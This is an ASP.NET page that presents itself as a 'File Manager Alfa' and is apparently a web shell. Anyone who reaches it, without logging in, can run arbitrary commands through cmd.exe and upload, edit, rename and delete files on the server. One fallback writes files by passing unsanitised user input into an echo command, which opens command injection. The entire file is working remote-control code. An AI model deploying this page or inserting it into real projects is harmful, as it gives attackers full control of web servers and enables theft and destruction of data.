<%@ Page Language="C#" Debug="false" EnableViewState="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Security.Cryptography" %>

<script runat="server">

    // ===================== KONFIGURASI =====================
    const string APP_TITLE = "File Manager Alfa";
    const string ROOT_DIR  = ""; // kosong = root aplikasi

    // ===================== HELPER UMUM =====================
    string RootPath
    {
        get
        {
            string r = Server.MapPath("~");
            if (!string.IsNullOrEmpty(ROOT_DIR))
            {
                string sub = Path.Combine(r, ROOT_DIR.TrimStart('\\', '/'));
                if (Directory.Exists(sub)) r = sub;
            }
            return r;
        }
    }

    string SafeFullPath(string rel)
    {
        try
        {
            if (string.IsNullOrEmpty(rel)) rel = "";
            rel = rel.Replace("\\", "/").TrimStart('/');
            string root = RootPath;
            string full = Path.GetFullPath(Path.Combine(root, rel.Replace("/", Path.DirectorySeparatorChar.ToString())));
            // Pastikan tetap di dalam root
            if (!full.StartsWith(root, StringComparison.OrdinalIgnoreCase))
                return root;
            return full;
        }
        catch { return RootPath; }
    }

    string RelPath(string full)
    {
        try
        {
            string root = RootPath;
            if (full.StartsWith(root, StringComparison.OrdinalIgnoreCase))
            {
                string r = full.Substring(root.Length).TrimStart(Path.DirectorySeparatorChar);
                return r.Replace("\\", "/");
            }
            return "";
        }
        catch { return ""; }
    }

    string Enc(string s) { return HttpUtility.UrlEncode(s ?? ""); }
    string Html(string s) { return HttpUtility.HtmlEncode(s ?? ""); }

    string FormatSize(long n)
    {
        if (n > 1048576) return Math.Round((double)n / 1048576, 1).ToString("0.0") + " MB";
        if (n > 1024)    return Math.Round((double)n / 1024, 1).ToString("0.0") + " KB";
        return n + " B";
    }

    string IconFor(string name, bool isDir)
    {
        if (isDir) return "📁";
        string ext = Path.GetExtension(name).ToLower();
        switch (ext)
        {
            case ".php": case ".aspx": case ".asp": case ".js": case ".css": case ".html": case ".htm":
            case ".py": case ".rb": case ".java": case ".c": case ".cpp": case ".cs": case ".go":
                return "📄";
            case ".jpg": case ".jpeg": case ".png": case ".gif": case ".bmp": case ".webp": case ".svg":
                return "🖼️";
            case ".zip": case ".rar": case ".7z": case ".tar": case ".gz":
                return "🗜️";
            case ".txt": case ".md": case ".log": case ".ini": case ".conf": case ".cfg":
                return "📝";
            case ".exe": case ".dll": case ".so": case ".bat": case ".cmd": case ".sh":
                return "⚙️";
            case ".mp3": case ".wav": case ".ogg": case ".flac":
                return "🎵";
            case ".mp4": case ".avi": case ".mkv": case ".mov":
                return "🎬";
            case ".pdf": return "📕";
            case ".doc": case ".docx": return "📘";
            case ".xls": case ".xlsx": return "📗";
            case ".ppt": case ".pptx": return "📙";
            default: return "📄";
        }
    }

    // ===================== COMMAND EXEC =====================
    string RunCmd(string cmd, int mode)
    {
        string output = "";
        string message = "";
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = "cmd.exe";
            psi.Arguments = "/c " + cmd;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;

            using (Process p = Process.Start(psi))
            {
                output = p.StandardOutput.ReadToEnd();
                string err = p.StandardError.ReadToEnd();
                p.WaitForExit(15000);
                if (!string.IsNullOrEmpty(err)) output += err;
            }
            message = "<h1>Run 1!</h1>";
        }
        catch
        {
            try
            {
                ProcessStartInfo psi2 = new ProcessStartInfo();
                psi2.FileName = "cmd.exe";
                psi2.Arguments = "/c " + cmd;
                psi2.RedirectStandardOutput = true;
                psi2.UseShellExecute = false;
                psi2.CreateNoWindow = true;
                using (Process p2 = Process.Start(psi2))
                {
                    output = p2.StandardOutput.ReadToEnd();
                    p2.WaitForExit(15000);
                }
                message = "<h1>Run 2!</h1>";
            }
            catch
            {
                message = "<h3>Not run!</h3>";
                output = "err_or";
            }
        }

        if (mode == 1 && output != "err_or") return "1";
        if (mode == 2) { Response.Write(message); return output; }
        return "0";
    }

    // ===================== FILE WRITE (BERLAPIS) =====================
    bool WriteFileSafe(string path, string content)
    {
        // 1. File.WriteAllText
        try { File.WriteAllText(path, content, Encoding.UTF8); return true; } catch { }
        // 2. FileStream
        try
        {
            using (FileStream fs = new FileStream(path, FileMode.Create, FileAccess.Write))
            using (StreamWriter sw = new StreamWriter(fs, Encoding.UTF8))
            { sw.Write(content); }
            return true;
        }
        catch { }
        // 3. cmd echo
        try { return RunCmd("echo " + content + " > " + path, 1) == "1"; } catch { }
        return false;
    }

    string ReadFileSafe(string path)
    {
        try { return File.ReadAllText(path); } catch { }
        try
        {
            using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read))
            using (StreamReader sr = new StreamReader(fs))
            { return sr.ReadToEnd(); }
        }
        catch { }
        return "";
    }

    // ===================== FILE UPLOAD (BERLAPIS) =====================
    bool UploadSafe(string path, HttpPostedFile file)
    {
        try { file.SaveAs(path); return true; } catch { }
        try
        {
            using (FileStream fs = new FileStream(path, FileMode.Create))
            { file.InputStream.CopyTo(fs); }
            return true;
        }
        catch { }
        try
        {
            byte[] buf = new byte[file.ContentLength];
            file.InputStream.Read(buf, 0, buf.Length);
            File.WriteAllBytes(path, buf);
            return true;
        }
        catch { }
        return false;
    }

    // ===================== DELETE =====================
    void DeleteSafe(string path)
    {
        try
        {
            if (File.Exists(path)) File.Delete(path);
            else if (Directory.Exists(path)) Directory.Delete(path, true);
        }
        catch { }
    }

    // ===================== RENAME =====================
    void RenameSafe(string oldP, string newP)
    {
        try
        {
            if (File.Exists(oldP)) File.Move(oldP, newP);
            else if (Directory.Exists(oldP)) Directory.Move(oldP, newP);
        }
        catch { }
    }

    // ===================== MAIN =====================
    protected void Page_Load(object sender, EventArgs e)
    {
        Response.ContentType = "text/html; charset=utf-8";
        try { RenderPage(); }
        catch (Exception ex)
        {
            Response.Write("<h3 style='color:red'>Error: " + Html(ex.Message) + "</h3>");
        }
    }

    void RenderPage()
    {
        // ===== Path saat ini =====
        string c = Request.QueryString["c"] ?? "";
        string fullCurrent = SafeFullPath(c);
        if (!Directory.Exists(fullCurrent)) fullCurrent = RootPath;
        string relCurrent = RelPath(fullCurrent);

        // ===== HEADER HTML =====
        Response.Write("<!DOCTYPE html><html><head>");
        Response.Write("<meta http-equiv='content-type' content='text/html; charset=utf-8'>");
        Response.Write("<meta name='viewport' content='width=device-width, initial-scale=1'>");
        Response.Write("<title>" + APP_TITLE + "</title>");
        Response.Write("<style type='text/css'>");
        Response.Write("*{box-sizing:border-box;margin:0;padding:0}");
        Response.Write("body{font-family:'Segoe UI',Tahoma,sans-serif;background:#0f1115;color:#e6e6e6;padding:16px}");
        Response.Write(".topbar{display:flex;flex-wrap:wrap;gap:8px;align-items:center;background:#1a1d24;border:1px solid #2a2f3a;border-radius:12px;padding:12px 16px;margin-bottom:16px}");
        Response.Write(".brand{font-weight:700;font-size:1.1rem;color:#4ade80;margin-right:12px}");
        Response.Write(".crumb{color:#93c5fd;text-decoration:none;font-size:0.95rem}");
        Response.Write(".crumb:hover{color:#f87171}");
        Response.Write(".crumb-sep{color:#4b5563}");
        Response.Write(".btn{display:inline-block;padding:7px 14px;border-radius:8px;border:1px solid #2a2f3a;background:#232733;color:#e6e6e6;text-decoration:none;font-size:0.9rem;cursor:pointer}");
        Response.Write(".btn:hover{background:#2e3444;border-color:#4ade80;color:#4ade80}");
        Response.Write(".btn-danger:hover{border-color:#f87171;color:#f87171}");
        Response.Write(".btn-primary{background:#16a34a;border-color:#16a34a;color:#fff}");
        Response.Write(".btn-primary:hover{background:#15803d;color:#fff}");
        Response.Write(".panel{background:#1a1d24;border:1px solid #2a2f3a;border-radius:12px;padding:16px;margin-bottom:16px}");
        Response.Write(".panel h3{color:#facc15;font-size:1rem;margin-bottom:10px}");
        Response.Write("input[type=text],input[type=file],textarea{width:100%;padding:8px 10px;border-radius:8px;border:1px solid #2a2f3a;background:#0f1115;color:#e6e6e6;font-family:inherit;font-size:0.9rem}");
        Response.Write("textarea{min-height:180px;resize:vertical;font-family:Consolas,monospace}");
        Response.Write("input[type=submit]{padding:8px 18px;border-radius:8px;border:none;background:#16a34a;color:#fff;font-weight:600;cursor:pointer;margin-top:8px}");
        Response.Write("input[type=submit]:hover{background:#15803d}");
        Response.Write("table{width:100%;border-collapse:collapse;background:#1a1d24;border:1px solid #2a2f3a;border-radius:12px;overflow:hidden}");
        Response.Write("thead th{background:#232733;color:#9ca3af;text-align:left;padding:10px 14px;font-size:0.8rem;text-transform:uppercase;letter-spacing:0.05em}");
        Response.Write("tbody td{padding:10px 14px;border-top:1px solid #2a2f3a;font-size:0.9rem}");
        Response.Write("tbody tr:hover{background:#232733}");
        Response.Write("a{color:#93c5fd;text-decoration:none}");
        Response.Write("a:hover{color:#f87171}");
        Response.Write(".act a{margin-right:10px;font-size:0.85rem}");
        Response.Write(".act a.del{color:#f87171}");
        Response.Write(".act a.ren{color:#facc15}");
        Response.Write(".act a.edit{color:#4ade80}");
        Response.Write(".msg{padding:10px 14px;border-radius:8px;margin-bottom:12px;font-weight:600}");
        Response.Write(".msg-ok{background:#064e3b;color:#6ee7b7;border:1px solid #065f46}");
        Response.Write(".msg-err{background:#7f1d1d;color:#fca5a5;border:1px solid #991b1b}");
        Response.Write("pre.out{background:#0f1115;border:1px solid #2a2f3a;border-radius:8px;padding:12px;overflow:auto;color:#a7f3d0;font-family:Consolas,monospace;font-size:0.85rem;white-space:pre-wrap}");
        Response.Write(".size{color:#9ca3af;font-size:0.85rem}");
        Response.Write(".date{color:#9ca3af;font-size:0.85rem}");
        Response.Write(".file-ico{margin-right:6px}");
        Response.Write("</style></head><body>");

        // ===== TOPBAR =====
        Response.Write("<div class='topbar'>");
        Response.Write("<span class='brand'>🗂️ " + APP_TITLE + "</span>");

        // Breadcrumb
        Response.Write("<a class='crumb' href='?c='>ROOT</a>");
        if (!string.IsNullOrEmpty(relCurrent))
        {
            string[] parts = relCurrent.Split(new char[] { '/' }, StringSplitOptions.RemoveEmptyEntries);
            string acc = "";
            foreach (string p in parts)
            {
                acc += p + "/";
                Response.Write("<span class='crumb-sep'>/</span>");
                Response.Write("<a class='crumb' href='?c=" + Enc(acc.TrimEnd('/')) + "'>" + Html(p) + "</a>");
            }
        }
        Response.Write("</div>");

        // ===== FORM HANDLERS =====
        // Rename
        if (Request.Form["new_n"] != null && Request.Form["old_n"] != null)
        {
            string oldP = SafeFullPath(Request.Form["old_n"]);
            string newP = SafeFullPath(Request.Form["new_n"]);
            RenameSafe(oldP, newP);
            Response.Write("<div class='msg msg-ok'>Renamed.</div>");
        }

        // Upload
        if (Request.Form["sub"] != null && Request.Form["sub"] == "Send")
        {
            if (Request.Files["fifi"] != null && Request.Files["fifi"].ContentLength > 0)
            {
                HttpPostedFile file = Request.Files["fifi"];
                string dest = Path.Combine(fullCurrent, Path.GetFileName(file.FileName));
                if (UploadSafe(dest, file))
                    Response.Write("<div class='msg msg-ok'>Uploaded: " + Html(Path.GetFileName(file.FileName)) + "</div>");
                else
                    Response.Write("<div class='msg msg-err'>Upload failed.</div>");
            }
        }

        // Command
        if (Request.Form["cme"] != null)
        {
            Response.Write("<div class='panel'><h3>Command Output</h3>");
            string outCmd = RunCmd(Request.Form["cme"], 2);
            Response.Write("<pre class='out'>" + Html(outCmd) + "</pre></div>");
        }

        // Edit existing file
        if (Request.Form["edit_n"] != null && Request.QueryString["ed"] != null)
        {
            string edP = SafeFullPath(Request.QueryString["ed"]);
            if (WriteFileSafe(edP, Request.Form["edit_n"]))
                Response.Write("<div class='msg msg-ok'>Saved.</div>");
            else
                Response.Write("<div class='msg msg-err'>Save failed.</div>");
        }

        // New file
        if (Request.Form["new_f"] != null && Request.Form["edit_f"] != null)
        {
            string newP = Path.Combine(fullCurrent, Request.Form["new_f"]);
            if (WriteFileSafe(newP, Request.Form["edit_f"]))
                Response.Write("<div class='msg msg-ok'>File created.</div>");
            else
                Response.Write("<div class='msg msg-err'>Create failed.</div>");
        }

        // New dir
        if (Request.Form["dii"] != null && Request.QueryString["di"] != null)
        {
            try
            {
                Directory.CreateDirectory(Path.Combine(fullCurrent, Request.Form["dii"]));
                Response.Write("<div class='msg msg-ok'>Directory created.</div>");
            }
            catch { Response.Write("<div class='msg msg-err'>Create dir failed.</div>"); }
        }

        // Delete
        if (Request.QueryString["de"] != null)
        {
            string deP = SafeFullPath(Request.QueryString["de"]);
            if (deP != RootPath && (File.Exists(deP) || Directory.Exists(deP)))
            {
                DeleteSafe(deP);
                Response.Write("<div class='msg msg-ok'>Deleted.</div>");
            }
        }

        // ===== ACTION BUTTONS =====
        Response.Write("<div class='panel'>");
        Response.Write("<a class='btn' href='?c=" + Enc(relCurrent) + "&uu=1'>⬆️ Upload</a> ");
        Response.Write("<a class='btn' href='?c=" + Enc(relCurrent) + "&nww=1'>➕ New File</a> ");
        Response.Write("<a class='btn' href='?c=" + Enc(relCurrent) + "&di=1'>📁 New Dir</a> ");
        Response.Write("<a class='btn' href='?c=" + Enc(relCurrent) + "&cmm=1'>⚡ Command</a> ");
        Response.Write("</div>");

        // ===== FORMS =====
        // Upload form
        if (Request.QueryString["uu"] != null)
        {
            Response.Write("<div class='panel'><h3>Upload File</h3>");
            Response.Write("<form method='post' action='?c=" + Enc(relCurrent) + "&uu=1' enctype='multipart/form-data'>");
            Response.Write("<input type='file' name='fifi'>");
            Response.Write("<input type='submit' name='sub' value='Send'>");
            Response.Write("</form></div>");
        }

        // New file form
        if (Request.QueryString["nww"] != null)
        {
            Response.Write("<div class='panel'><h3>New File</h3>");
            Response.Write("<form method='post' action='?c=" + Enc(relCurrent) + "&nww=1'>");
            Response.Write("<label style='color:#9ca3af;font-size:0.85rem'>File name</label>");
            Response.Write("<input type='text' name='new_f' placeholder='example.txt' style='margin-bottom:8px'>");
            Response.Write("<label style='color:#9ca3af;font-size:0.85rem'>Content</label>");
            Response.Write("<textarea name='edit_f'></textarea>");
            Response.Write("<input type='submit' value='Save'>");
            Response.Write("</form></div>");
        }

        // New dir form
        if (Request.QueryString["di"] != null)
        {
            Response.Write("<div class='panel'><h3>New Directory</h3>");
            Response.Write("<form method='post' action='?c=" + Enc(relCurrent) + "&di=1'>");
            Response.Write("<input type='text' name='dii' placeholder='folder-name'>");
            Response.Write("<input type='submit' value='Create'>");
            Response.Write("</form></div>");
        }

        // Command form
        if (Request.QueryString["cmm"] != null)
        {
            Response.Write("<div class='panel'><h3>Run Command</h3>");
            Response.Write("<form method='post' action='?c=" + Enc(relCurrent) + "&cmm=1'>");
            Response.Write("<input type='text' name='cme' placeholder='whoami'>");
            Response.Write("<input type='submit' value='Run'>");
            Response.Write("</form></div>");
        }

        // Rename form
        if (Request.QueryString["re"] != null)
        {
            string reP = SafeFullPath(Request.QueryString["re"]);
            if (File.Exists(reP) || Directory.Exists(reP))
            {
                Response.Write("<div class='panel'><h3>Rename</h3>");
                Response.Write("<form method='post' action='?c=" + Enc(relCurrent) + "&re=" + Enc(Request.QueryString["re"]) + "'>");
                Response.Write("<label style='color:#9ca3af;font-size:0.85rem'>" + Html(Request.QueryString["re"]) + "</label>");
                Response.Write("<input type='text' name='new_n' placeholder='new-name'>");
                Response.Write("<input type='hidden' name='old_n' value='" + Html(Request.QueryString["re"]) + "'>");
                Response.Write("<input type='submit' value='Rename'>");
                Response.Write("</form></div>");
            }
        }

        // Edit form
        if (Request.QueryString["ed"] != null)
        {
            string edP = SafeFullPath(Request.QueryString["ed"]);
            if (File.Exists(edP))
            {
                Response.Write("<div class='panel'><h3>Edit: " + Html(Request.QueryString["ed"]) + "</h3>");
                Response.Write("<form method='post' action='?c=" + Enc(relCurrent) + "&ed=" + Enc(Request.QueryString["ed"]) + "'>");
                Response.Write("<textarea name='edit_n'>" + Html(ReadFileSafe(edP)) + "</textarea>");
                Response.Write("<input type='submit' value='Save'>");
                Response.Write("</form></div>");
            }
        }

        // ===== FILE LIST =====
        Response.Write("<table><thead><tr>");
        Response.Write("<th style='width:50%'>Name</th>");
        Response.Write("<th style='width:12%'>Size</th>");
        Response.Write("<th style='width:18%'>Modified</th>");
        Response.Write("<th style='width:20%'>Actions</th>");
        Response.Write("</tr></thead><tbody>");

        // Parent dir
        string parentRel = "";
        if (!string.IsNullOrEmpty(relCurrent))
        {
            string parentFull = Directory.GetParent(fullCurrent) != null ? Directory.GetParent(fullCurrent).FullName : RootPath;
            parentRel = RelPath(parentFull);
        }
        Response.Write("<tr><td><a href='?c=" + Enc(parentRel) + "'><span class='file-ico'>↩️</span> .. (Parent)</a></td><td>-</td><td>-</td><td>-</td></tr>");

        // List entries
        try
        {
            string[] entries = Directory.GetFileSystemEntries(fullCurrent);
            Array.Sort(entries, StringComparer.OrdinalIgnoreCase);

            // Directories first
            List<string> dirs = new List<string>();
            List<string> files = new List<string>();
            foreach (string e in entries)
            {
                if (Directory.Exists(e)) dirs.Add(e);
                else if (File.Exists(e)) files.Add(e);
            }

            foreach (string d in dirs)
            {
                string name = Path.GetFileName(d);
                string rel = RelPath(d);
                DirectoryInfo di = new DirectoryInfo(d);
                Response.Write("<tr>");
                Response.Write("<td><a href='?c=" + Enc(rel) + "'><span class='file-ico'>" + IconFor(name, true) + "</span>" + Html(name) + "/</a></td>");
                Response.Write("<td class='size'>dir</td>");
                Response.Write("<td class='date'>" + di.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "</td>");
                Response.Write("<td class='act'>");
                Response.Write("<a class='ren' href='?c=" + Enc(relCurrent) + "&re=" + Enc(name) + "'>Rename</a>");
                Response.Write("<a class='del' href='?c=" + Enc(relCurrent) + "&de=" + Enc(name) + "' onclick=\"return confirm('Delete folder?');\">Delete</a>");
                Response.Write("<a class='edit' href='?c=" + Enc(rel) + "'>Open</a>");
                Response.Write("</td></tr>");
            }

            foreach (string f in files)
            {
                string name = Path.GetFileName(f);
                FileInfo fi = new FileInfo(f);
                string rel = RelPath(f);
                Response.Write("<tr>");
                Response.Write("<td><a href='?c=" + Enc(relCurrent) + "&ed=" + Enc(name) + "'><span class='file-ico'>" + IconFor(name, false) + "</span>" + Html(name) + "</a></td>");
                Response.Write("<td class='size'>" + FormatSize(fi.Length) + "</td>");
                Response.Write("<td class='date'>" + fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "</td>");
                Response.Write("<td class='act'>");
                Response.Write("<a class='edit' href='?c=" + Enc(relCurrent) + "&ed=" + Enc(name) + "'>Edit</a>");
                Response.Write("<a class='del' href='?c=" + Enc(relCurrent) + "&de=" + Enc(name) + "' onclick=\"return confirm('Delete file?');\">Delete</a>");
                Response.Write("<a class='ren' href='?c=" + Enc(relCurrent) + "&re=" + Enc(name) + "'>Rename</a>");
                Response.Write("</td></tr>");
            }
        }
        catch (Exception ex)
        {
            Response.Write("<tr><td colspan='4' style='color:#f87171'>Cannot read directory: " + Html(ex.Message) + "</td></tr>");
        }

        Response.Write("</tbody></table>");
        Response.Write("<div style='text-align:center;color:#4b5563;font-size:0.8rem;margin-top:16px'>" + APP_TITLE + " &middot; ASP.NET</div>");
        Response.Write("</body></html>");
    }

</script>